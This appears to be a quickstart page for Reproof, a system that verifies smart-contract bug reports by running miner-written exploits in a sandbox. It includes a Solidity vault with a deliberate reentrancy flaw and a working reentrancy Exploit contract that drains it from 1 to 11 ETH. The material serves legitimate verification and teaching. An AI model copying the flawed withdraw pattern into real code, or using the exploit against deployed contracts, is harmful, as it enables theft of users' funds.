---
title: Quickstart
description: Send a bug report to the live subnet, wait for the verdict, and re-run the proof on your own machine.
---

This walkthrough repeats a run made on subnet 709 on 15 December 2026, with the real outputs. It sends three reports about one small contract: a true report, a false report on the same code, and the false report again after the bug was fixed.

> [!IMPORTANT]
> Today the intake is a directory on the validator's machine, so these commands run there. With an API key for the [hosted intake](/docs/guides/send-reports/#through-a-hosted-intake), the same commands take `--gateway URL` and run anywhere. If you run your own validator, you have your own intake; see [Run a validator](/docs/guides/run-a-validator/).

## Before you start

You need the Reproof repository with its virtual environment, Docker, and the EVM sandbox image, as in [Run a validator](/docs/guides/run-a-validator/). The commands below assume you are in the repository and use the testnet validator's directories:

```bash
cd ~/reproof
INTAKE=runs/testnet-709/intake
STATE=runs/testnet-709/state
```

## Prepare the three inputs

A submission is the code, the report, and a spec. The example is the `reentrancy-vault` case from the public corpus ([`corpus/evm/reentrancy-vault`](https://github.com/mdlog/reproof/tree/main/corpus/evm/reentrancy-vault)).

### The code

A directory of Solidity files. It must contain `Setup.sol` with `contract Setup`, which deploys the system under test and exposes it through getters such as `target()`.

```solidity
// Vault.sol: a pooled ETH vault
function withdraw() external {
    uint256 amount = balanceOf[msg.sender];
    require(amount > 0, "nothing to withdraw");
    (bool ok,) = msg.sender.call{value: amount}("");
    require(ok, "transfer failed");
    balanceOf[msg.sender] = 0;
    emit Withdrawal(msg.sender, amount);
}
```

```solidity
// Setup.sol: deploys the vault and deposits other users' funds into it
contract Setup {
    Vault public immutable vault;

    constructor() payable {
        vault = new Vault();
        vault.deposit{value: msg.value}();
    }

    function target() external view returns (address) {
        return address(vault);
    }
}
```

### The report

The report as the reporter wrote it, in markdown:

```text
# Reentrancy in Vault.withdraw()

withdraw() sends ETH to the caller before it sets the caller's balance to zero.
A contract caller can re-enter withdraw() from its receive() hook while its
recorded balance is still non-zero.

Impact: a depositor can withdraw its deposit repeatedly and take the ETH that
belongs to other depositors.
```

### The spec

The spec says what "exploited" means, and it comes from you, not from the reporter. This one reads: the vault starts with 10 ETH of other users' money, the attacker has 1 ETH, and the report is true only if the attacker ends at least 9 ETH richer.

```json
{
  "setup_value_wei": "10000000000000000000",
  "attacker_budget_wei": "1000000000000000000",
  "run_value_wei": "1000000000000000000",
  "effects": [{"kind": "eth_profit", "min_wei": "9000000000000000000"}]
}
```

All effect kinds are listed in [Spec format](/docs/reference/spec/).

## Send it and read the verdict

{{steps}}
1. **Submit the report.** The command checks that the validator could run the submission (a `Setup.sol`, at least one effect, a non-empty report, at most 2 MiB of code) and prints a submission id.

   ```bash
   .venv/bin/reproof check submit --intake $INTAKE --snapshot ./vault --report ./report.md --spec ./spec.json
   ```

   ```text
   vault-70e963b6
   ```

2. **Wait for the verdict.** `--out` writes the exploit of a confirmed report to that directory.

   ```bash
   .venv/bin/reproof check wait vault-70e963b6 --intake $INTAKE --state $STATE --out ./poc
   ```

   ```text
   vault-70e963b6: confirmed
     time to verdict  128 s (block 8664272)
     miners asked     4: 2 confirm, 1 refute, 0 abstain
     proved by        5FesHBd5iVqK...
     root cause       Vault.sol:withdraw (external call before the balance is zeroed)
     The PoC reproduced the spec's effect in the validator's sandbox. `reproof check replay` re-runs it on this machine.
     wrote ./poc/Exploit.sol
   ```

3. **Re-run the proof yourself.** This runs the miner's exploit against your snapshot under your spec, in the same Docker sandbox, on your machine. You do not have to trust the validator.

   ```bash
   .venv/bin/reproof check replay vault-70e963b6 --intake $INTAKE --state $STATE
   ```

   ```text
   vault-70e963b6: REPRODUCED on this machine (docker, stage done, 0.3 s)
      {"kind": "eth_profit", "held": true, "before": {"attacker_wei": "1000000000000000000"}, "after": {"attacker_wei": "11000000000000000000"}}
   ```
{{/steps}}

## What just happened

The validator put the report into its next round, disguised like every other task, and sent it to four miners drawn at random. The miner with UID 5, running on a VPS, answered CONFIRM with this exploit:

```solidity
contract Exploit {
    IVault private vault;

    function run(address setup) external payable {
        vault = IVault(ISetup(setup).target());
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= msg.value) {
            vault.withdraw();
        }
    }
}
```

The validator ran it in its sandbox and read the attacker's balance before and after: 1 ETH, then 11 ETH. That meets the spec, so the report is `confirmed`. The whole round is described in [Round lifecycle](/docs/how-it-works/round/).

## A false report on fixed code

The same run sent a confident but false report, titled "Critical: integer overflow in Vault lets anyone drain all ETH". Solidity 0.8 checks arithmetic, so the claim is wrong. Sent against the fixed vault, where `withdraw()` zeroes the balance before paying out, it came back like this:

```text
vault-patched-fbf012bb: likely_invalid
  time to verdict  36 s (block 8664278)
  miners asked     4: 1 confirm, 3 refute, 0 abstain
  refuted by       3 miner(s) with canary skill 1.883
  No PoC reproduced. This is an opinion weighted by measured track record, not a proof.
```

The one CONFIRM came from a miner that confirms everything; its exploit failed in the sandbox.

> [!WARNING]
> **Reproof proves the impact, not the reporter's explanation.** The same false "overflow" report, sent against the vulnerable vault, came back `confirmed` in 102 seconds: the code really can be drained, through reentrancy. The verdict's `root cause` line (`Vault.sol:withdraw`) shows the real mechanism, which differs from the report's claim. Read that line before you credit or pay a reporter.

## What this run shows

These reports come from the public corpus, whose bug classes the testnet miners already know. The run shows that the delivery path works end to end: a report gets in, comes back with a verdict in seconds to minutes, and a confirmed verdict can be checked without trusting anyone. It does not show how the subnet performs on code no miner has seen; see [Limits and roadmap](/docs/reference/limits/).

## Next steps

- [Send reports](/docs/guides/send-reports/): write your own `Setup.sol` and spec, and send C code.
- [Verdicts](/docs/how-it-works/verdicts/): how `confirmed`, `likely_invalid` and `undecided` are decided.
- [Oracle and sandbox](/docs/how-it-works/oracle/): what exactly is checked, and where.
